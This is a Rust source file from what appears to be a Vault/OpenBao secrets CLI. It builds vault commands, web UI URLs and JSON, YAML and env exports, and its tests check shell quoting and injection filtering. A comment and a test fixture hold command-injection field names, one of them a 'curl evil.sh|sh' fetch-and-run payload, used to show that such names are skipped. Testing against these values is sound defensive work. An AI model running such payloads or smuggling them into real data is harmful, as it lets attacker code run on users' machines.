//! Ways to hand a secret to something else: a `vault` command line, a web UI URL, the
//! fields as JSON or as `KEY=value` lines.

use secrecy::{ExposeSecret, SecretString};
use serde::Deserialize;

use crate::config::Profile;
use crate::target::{self, Known, Target};
use crate::vault::{Flavor, ServerInfo};

/// The `vault kv` command that shows `target`: `get` for a secret, `list` for a
/// directory.
pub fn command(target: &Target, namespace: Option<&str>) -> String {
    let ns = namespace
        .map(|ns| format!(" -namespace={}", shell_quote(ns)))
        .unwrap_or_default();
    match target {
        Target::Secret(e) => format!(
            "vault kv get{ns} -mount={} {}",
            shell_quote(&e.mount),
            shell_quote(&e.path)
        ),
        Target::Dir { mount, dir } if dir.is_empty() => {
            format!("vault kv list{ns} {}", shell_quote(&format!("{mount}/")))
        }
        Target::Dir { mount, dir } => format!(
            "vault kv list{ns} -mount={} {}",
            shell_quote(mount),
            shell_quote(dir)
        ),
    }
}

/// Which web UI the server has, which decides what its URLs look like.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum WebUi {
    /// The KV pages of Vault 1.15 and later: `…/<mount>/kv/<path>/details`.
    #[default]
    Kv,
    /// The older pages, which OpenBao kept: `…/<mount>/show/<path>`.
    Legacy,
}

impl WebUi {
    /// As written in the config's `web_ui`.
    pub const fn name(self) -> &'static str {
        match self {
            Self::Kv => "kv",
            Self::Legacy => "legacy",
        }
    }

    pub fn for_server(server: &ServerInfo) -> Self {
        match (server.flavor, server.release()) {
            (Flavor::OpenBao, _) => Self::Legacy,
            (Flavor::Vault, Some(release)) if release < (1, 15) => Self::Legacy,
            (Flavor::Vault, _) => Self::Kv,
        }
    }
}

/// The web UI page for `target`.
pub fn ui_url(addr: &str, target: &Target, namespace: Option<&str>, ui: WebUi) -> String {
    let base = addr.trim_end_matches('/');
    let page = match (ui, target) {
        (WebUi::Kv, Target::Secret(e)) => {
            format!("{}/kv/{}/details", encode(&e.mount), encode(&e.path))
        }
        (WebUi::Kv, Target::Dir { mount, dir }) if dir.is_empty() => {
            format!("{}/kv/list", encode(mount))
        }
        (WebUi::Kv, Target::Dir { mount, dir }) => {
            format!("{}/kv/list/{}", encode(mount), encode_segments(dir))
        }
        // The older UI takes the path with its slashes, one segment after another.
        (WebUi::Legacy, Target::Secret(e)) => {
            format!("{}/show/{}", encode(&e.mount), encode_segments(&e.path))
        }
        (WebUi::Legacy, Target::Dir { mount, dir }) => {
            format!("{}/list/{}", encode(mount), encode_segments(dir))
        }
    };
    let query = namespace
        .map(|ns| format!("?namespace={}", encode(ns)))
        .unwrap_or_default();
    format!("{base}/ui/vault/secrets/{page}{query}")
}

/// The web UI page of whatever `input` names (a path, an API path, a `vault kv`
/// command or a UI URL), for `vlt open`. `known` tells secrets from directories
/// when the input does not; a `--path` scope refuses anything outside it, as the
/// `:` prompt does.
pub fn ui_url_for(
    input: &str,
    profile: &Profile,
    known: &impl Known,
    ui: WebUi,
) -> Result<String, String> {
    let target = target::parse(input, known).ok_or_else(|| {
        format!("`{input}` is not a Vault path, `vault kv` command or web UI URL")
    })?;
    if let Some(scope) = &profile.scope {
        let (mount, path) = match &target {
            Target::Secret(e) => (&e.mount, &e.path),
            Target::Dir { mount, dir } => (mount, dir),
        };
        if !scope.contains(mount, path) {
            return Err(format!(
                "{mount}/{path} is outside --path {}",
                scope.label()
            ));
        }
    }
    Ok(ui_url(
        &profile.addr,
        &target,
        profile.namespace.as_deref(),
        ui,
    ))
}

/// What stands in for a value that is not revealed.
pub const MASK: &str = "••••••••••••";

/// A document format for a secret's fields.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Format {
    Json,
    Yaml,
}

impl Format {
    pub const fn name(self) -> &'static str {
        match self {
            Self::Json => "JSON",
            Self::Yaml => "YAML",
        }
    }
}

/// The fields as a document; a field whose index `shown` rejects gets [`MASK`] in
/// place of its value.
pub fn document(
    fields: &[(String, SecretString)],
    format: Format,
    shown: impl Fn(usize) -> bool,
) -> SecretString {
    let pairs: Vec<(&str, &str)> = fields
        .iter()
        .enumerate()
        .map(|(i, (k, v))| {
            let value = if shown(i) { v.expose_secret() } else { MASK };
            (k.as_str(), value)
        })
        .collect();
    SecretString::from(match format {
        Format::Json => json_text(&pairs),
        Format::Yaml => yaml_text(&pairs),
    })
}

fn json_text(pairs: &[(&str, &str)]) -> String {
    let map: serde_json::Map<String, serde_json::Value> = pairs
        .iter()
        .map(|(k, v)| ((*k).to_owned(), (*v).into()))
        .collect();
    serde_json::to_string_pretty(&map).unwrap_or_default()
}

/// YAML for a flat map of strings: plain scalars when unambiguous, block scalars for
/// multi-line values, JSON-style double quotes (valid YAML) otherwise.
fn yaml_text(pairs: &[(&str, &str)]) -> String {
    if pairs.is_empty() {
        return "{}".to_owned();
    }
    let mut out = Vec::new();
    for (key, value) in pairs {
        let key = yaml_scalar(key);
        match block_scalar(value) {
            Some(block) => out.push(format!("{key}: {block}")),
            None => out.push(format!("{key}: {}", yaml_scalar(value))),
        }
    }
    out.join("\n")
}

/// `|` / `|-` and the indented lines, when a block scalar renders `value` exactly.
fn block_scalar(value: &str) -> Option<String> {
    let (body, chomp) = match value.strip_suffix('\n') {
        Some(rest) if !rest.ends_with('\n') => (rest, ""),
        Some(_) => return None,
        None => (value, "-"),
    };
    // YAML takes the block's indentation from its first non-empty line. A value whose
    // first non-empty line starts with a space would make that line more indented than
    // the rest, so the block would not read back.
    let first = body.lines().find(|l| !l.is_empty()).unwrap_or_default();
    let simple = body.contains('\n')
        && !first.starts_with(' ')
        && !body.contains('\r')
        && body.lines().all(|l| l.trim_end() == l);
    if !simple {
        return None;
    }
    let lines: Vec<String> = body
        .split('\n')
        .map(|l| {
            if l.is_empty() {
                String::new()
            } else {
                format!("  {l}")
            }
        })
        .collect();
    Some(format!("|{chomp}\n{}", lines.join("\n")))
}

/// `s` as a YAML scalar that reads back as the same string.
fn yaml_scalar(s: &str) -> String {
    const RESERVED: &[&str] = &[
        "true", "false", "yes", "no", "on", "off", "y", "n", "null", "~", ".inf", "-.inf", ".nan",
    ];
    let first = s.chars().next();
    let plain = first
        .is_some_and(|c| !"-?:,[]{}#&*!|>'\"%@`.+ ".contains(c) && !c.is_ascii_digit())
        && s.trim() == s
        && !s.ends_with(':')
        && !s.contains(": ")
        && !s.contains(" #")
        && !s.chars().any(char::is_control)
        && !RESERVED.contains(&s.to_ascii_lowercase().as_str());
    if plain {
        s.to_owned()
    } else {
        serde_json::to_string(s).unwrap_or_default()
    }
}

/// [`env`]'s output: the lines to copy and the field names left out.
pub struct EnvExport {
    pub text: SecretString,
    pub skipped: Vec<String>,
}

/// The fields as `KEY=value` lines, values shell-quoted when they need it.
///
/// People paste this into `eval`, `source` or a `.env` file, and field names
/// are written by anyone who can write the secret, so a name is only emitted
/// when it is a plain shell variable name. Anything else (`a;rm -rf ~`, a
/// newline, `my-key`) could run a command or break the assignment, and is
/// returned in `skipped` instead.
pub fn env(fields: &[(String, SecretString)]) -> EnvExport {
    let mut lines = Vec::new();
    let mut skipped = Vec::new();
    for (k, v) in fields {
        if is_env_name(k) {
            lines.push(format!("{k}={}", shell_quote(v.expose_secret())));
        } else {
            skipped.push(k.clone());
        }
    }
    EnvExport {
        text: SecretString::from(lines.join("\n")),
        skipped,
    }
}

/// Whether `k` matches `[A-Za-z_][A-Za-z0-9_]*`, a portable shell variable name.
fn is_env_name(k: &str) -> bool {
    let mut chars = k.chars();
    chars
        .next()
        .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// `s` as one shell word: as is when safe, else in single quotes.
pub fn shell_quote(s: &str) -> String {
    let safe = |c: char| c.is_ascii_alphanumeric() || "_-./:@%+=,".contains(c);
    if !s.is_empty() && s.chars().all(safe) {
        s.to_owned()
    } else {
        format!("'{}'", s.replace('\'', r"'\''"))
    }
}

/// [`encode`] each `/`-separated segment, keeping the slashes.
fn encode_segments(s: &str) -> String {
    s.split('/').map(encode).collect::<Vec<_>>().join("/")
}

/// Percent-encode everything but RFC 3986 unreserved characters (so `/` too).
fn encode(s: &str) -> String {
    let mut out = String::new();
    for byte in s.bytes() {
        if byte.is_ascii_alphanumeric() || b"-._~".contains(&byte) {
            out.push(byte as char);
        } else {
            out.push_str(&format!("%{byte:02X}"));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::index::SecretEntry;

    fn secret() -> Target {
        Target::Secret(SecretEntry {
            mount: "secrets".into(),
            path: "app/prd/db".into(),
        })
    }

    fn dir(dir: &str) -> Target {
        Target::Dir {
            mount: "secrets".into(),
            dir: dir.into(),
        }
    }

    #[test]
    fn commands() {
        assert_eq!(
            command(&secret(), None),
            "vault kv get -mount=secrets app/prd/db"
        );
        assert_eq!(
            command(&secret(), Some("team a")),
            "vault kv get -namespace='team a' -mount=secrets app/prd/db"
        );
        assert_eq!(
            command(&dir("app/"), None),
            "vault kv list -mount=secrets app/"
        );
        assert_eq!(command(&dir(""), None), "vault kv list secrets/");
    }

    #[test]
    fn urls() {
        assert_eq!(
            ui_url("https://v.example/", &secret(), None, WebUi::Kv),
            "https://v.example/ui/vault/secrets/secrets/kv/app%2Fprd%2Fdb/details"
        );
        assert_eq!(
            ui_url("https://v.example", &dir("app/"), Some("team"), WebUi::Kv),
            "https://v.example/ui/vault/secrets/secrets/kv/list/app/?namespace=team"
        );
    }

    #[test]
    fn legacy_urls() {
        let url = |target: &Target| ui_url("https://v.example/", target, None, WebUi::Legacy);
        assert_eq!(
            url(&secret()),
            "https://v.example/ui/vault/secrets/secrets/show/app/prd/db"
        );
        assert_eq!(
            url(&dir("app/")),
            "https://v.example/ui/vault/secrets/secrets/list/app/"
        );
        assert_eq!(
            url(&dir("")),
            "https://v.example/ui/vault/secrets/secrets/list/"
        );
        let odd = Target::Secret(SecretEntry {
            mount: "secrets".into(),
            path: "a b/c?d".into(),
        });
        assert_eq!(
            url(&odd),
            "https://v.example/ui/vault/secrets/secrets/show/a%20b/c%3Fd"
        );
    }

    #[test]
    fn web_ui_follows_the_server() {
        let server = |flavor, version: &str| ServerInfo {
            flavor,
            version: Some(version.into()),
        };
        assert_eq!(
            WebUi::for_server(&server(Flavor::OpenBao, "2.7.3")),
            WebUi::Legacy
        );
        assert_eq!(
            WebUi::for_server(&server(Flavor::Vault, "2.2.1")),
            WebUi::Kv
        );
        assert_eq!(
            WebUi::for_server(&server(Flavor::Vault, "1.15.0+ent")),
            WebUi::Kv
        );
        assert_eq!(
            WebUi::for_server(&server(Flavor::Vault, "1.14.8")),
            WebUi::Legacy
        );
        let unknown = ServerInfo {
            flavor: Flavor::Vault,
            version: None,
        };
        assert_eq!(WebUi::for_server(&unknown), WebUi::Kv);
    }

    #[test]
    fn url_for_any_input() {
        let mut config = crate::config::resolve(
            crate::config::FileConfig::default(),
            None,
            Some("https://v.example"),
            None,
        )
        .unwrap();
        let index = crate::index::Index::default();
        let url = |input: &str, profile: &Profile| ui_url_for(input, profile, &index, WebUi::Kv);
        let details = "https://v.example/ui/vault/secrets/secrets/kv/app%2Fprd%2Fdb/details";
        assert_eq!(
            url("secrets/app/prd/db", config.profile()).unwrap(),
            details
        );
        assert_eq!(
            url("vault kv get -mount=secrets app/prd/db", config.profile()).unwrap(),
            details
        );
        assert_eq!(
            url("secrets/app/", config.profile()).unwrap(),
            "https://v.example/ui/vault/secrets/secrets/kv/list/app/"
        );
        assert!(url("", config.profile()).is_err());

        config.confine(&["secrets/other/".into()]).unwrap();
        let err = url("secrets/app/prd/db", config.profile()).unwrap_err();
        assert!(err.contains("outside --path secrets/other/"), "{err}");
        assert!(url("secrets/other/x", config.profile()).is_ok());
    }

    #[test]
    fn urls_and_commands_parse_back() {
        struct NoIndex;
        impl crate::target::Known for NoIndex {
            fn mounts(&self) -> &[String] {
                &[]
            }
            fn is_secret(&self, _: &SecretEntry) -> bool {
                false
            }
            fn is_dir(&self, _: &str, _: &str) -> bool {
                false
            }
        }
        let odd = |path: &str| {
            Target::Secret(SecretEntry {
                mount: "secrets".into(),
                path: path.into(),
            })
        };
        let odd_dir = Target::Dir {
            mount: "team/kv".into(),
            dir: "team #1/50% off?/a b/".into(),
        };
        for target in [
            secret(),
            dir("app/"),
            dir(""),
            odd_dir,
            odd("team #1/a?b%c d"),
        ] {
            for ui in [WebUi::Kv, WebUi::Legacy] {
                let url = ui_url("https://v.example", &target, None, ui);
                assert_eq!(
                    crate::target::parse(&url, &NoIndex),
                    Some(target.clone()),
                    "{url}"
                );
            }
            let cmd = command(&target, None);
            assert_eq!(crate::target::parse(&cmd, &NoIndex), Some(target), "{cmd}");
        }
    }

    fn yaml(pairs: &[(&str, &str)]) -> String {
        yaml_text(pairs)
    }

    #[test]
    fn yaml_scalars_read_back_as_strings() {
        assert_eq!(yaml(&[("USER", "app")]), "USER: app");
        assert_eq!(yaml(&[("PORT", "5432")]), "PORT: \"5432\"");
        assert_eq!(yaml(&[("ON", "yes")]), "\"ON\": \"yes\"");
        assert_eq!(yaml(&[("A", "")]), "A: \"\"");
        assert_eq!(yaml(&[("A", "x: y #z")]), "A: \"x: y #z\"");
        assert_eq!(yaml(&[("A", " padded")]), "A: \" padded\"");
        assert_eq!(yaml(&[("A", "-----BEGIN")]), "A: \"-----BEGIN\"");
        assert_eq!(yaml(&[]), "{}");
    }

    #[test]
    fn yaml_block_scalars_for_multiline_values() {
        assert_eq!(yaml(&[("K", "a\nb")]), "K: |-\n  a\n  b");
        assert_eq!(yaml(&[("K", "a\n\nb\n")]), "K: |\n  a\n\n  b");
        // Not exact as a block: quoted instead.
        assert_eq!(yaml(&[("K", "a\nb\n\n")]), "K: \"a\\nb\\n\\n\"");
        assert_eq!(yaml(&[("K", " a\nb")]), "K: \" a\\nb\"");
    }

    /// Read back `K: |`/`K: |-` as YAML does: the indentation comes from the first
    /// non-empty line and every later non-empty line must have at least that much.
    /// There is no YAML parser in the dependency tree, and this is all the block
    /// form `block_scalar` emits needs. `None` when the text is not a valid block.
    fn read_block(doc: &str) -> Option<String> {
        let (head, body) = doc.split_once('\n')?;
        let keep = match head.strip_prefix("K: |")? {
            "" => true,
            "-" => false,
            _ => return None,
        };
        let lines: Vec<&str> = body.split('\n').collect();
        let indent = lines.iter().find(|l| !l.is_empty())?.len()
            - lines
                .iter()
                .find(|l| !l.is_empty())?
                .trim_start_matches(' ')
                .len();
        let mut out = Vec::new();
        for l in &lines {
            if l.is_empty() {
                out.push("");
            } else if l.len() >= indent && l[..indent].chars().all(|c| c == ' ') {
                out.push(&l[indent..]);
            } else {
                return None;
            }
        }
        let mut text = out.join("\n");
        if keep {
            text.push('\n');
        }
        Some(text)
    }

    #[test]
    fn yaml_block_scalars_read_back() {
        for value in [
            "a\nb",
            "a\n\nb\n",
            "a\n  b\nc",
            "\nx\ny",
            "\n\nx\ny\n",
            "a\n b\n",
        ] {
            let doc = yaml(&[("K", value)]);
            assert_eq!(read_block(&doc).as_deref(), Some(value), "{doc:?}");
        }
        // A first non-empty line that starts with a space cannot be a block: the
        // indentation would be taken from it. Quote the value instead.
        for value in ["\n  x\ny", "\n x\ny\n", " x\ny"] {
            let doc = yaml(&[("K", value)]);
            assert_eq!(doc, format!("K: {}", serde_json::to_string(value).unwrap()));
        }
    }

    #[test]
    fn env_and_json() {
        let fields = vec![
            ("USER".to_owned(), SecretString::from("app".to_owned())),
            (
                "PASS".to_owned(),
                SecretString::from("it's a $ecret".to_owned()),
            ),
        ];
        let export = env(&fields);
        assert_eq!(
            export.text.expose_secret(),
            "USER=app\nPASS='it'\\''s a $ecret'"
        );
        assert!(export.skipped.is_empty());
        let doc = document(&fields, Format::Json, |_| true);
        let json: serde_json::Value = serde_json::from_str(doc.expose_secret()).unwrap();
        assert_eq!(json["PASS"], "it's a $ecret");
        let masked = document(&fields, Format::Json, |i| i == 0);
        assert!(!masked.expose_secret().contains("ecret"));
        assert!(masked.expose_secret().contains(MASK));
    }

    #[test]
    fn env_skips_names_that_are_not_shell_variables() {
        let keys = [
            "USER",
            "x;curl evil.sh|sh;y",
            "_x1",
            "a\nb",
            "my-key",
            "1X",
            "my key",
            "ÉTÉ",
            "",
        ];
        let fields: Vec<_> = keys
            .iter()
            .map(|k| ((*k).to_owned(), SecretString::from("v".to_owned())))
            .collect();
        let export = env(&fields);
        assert_eq!(export.text.expose_secret(), "USER=v\n_x1=v");
        assert_eq!(
            export.skipped,
            [
                "x;curl evil.sh|sh;y",
                "a\nb",
                "my-key",
                "1X",
                "my key",
                "ÉTÉ",
                ""
            ]
        );
    }
}
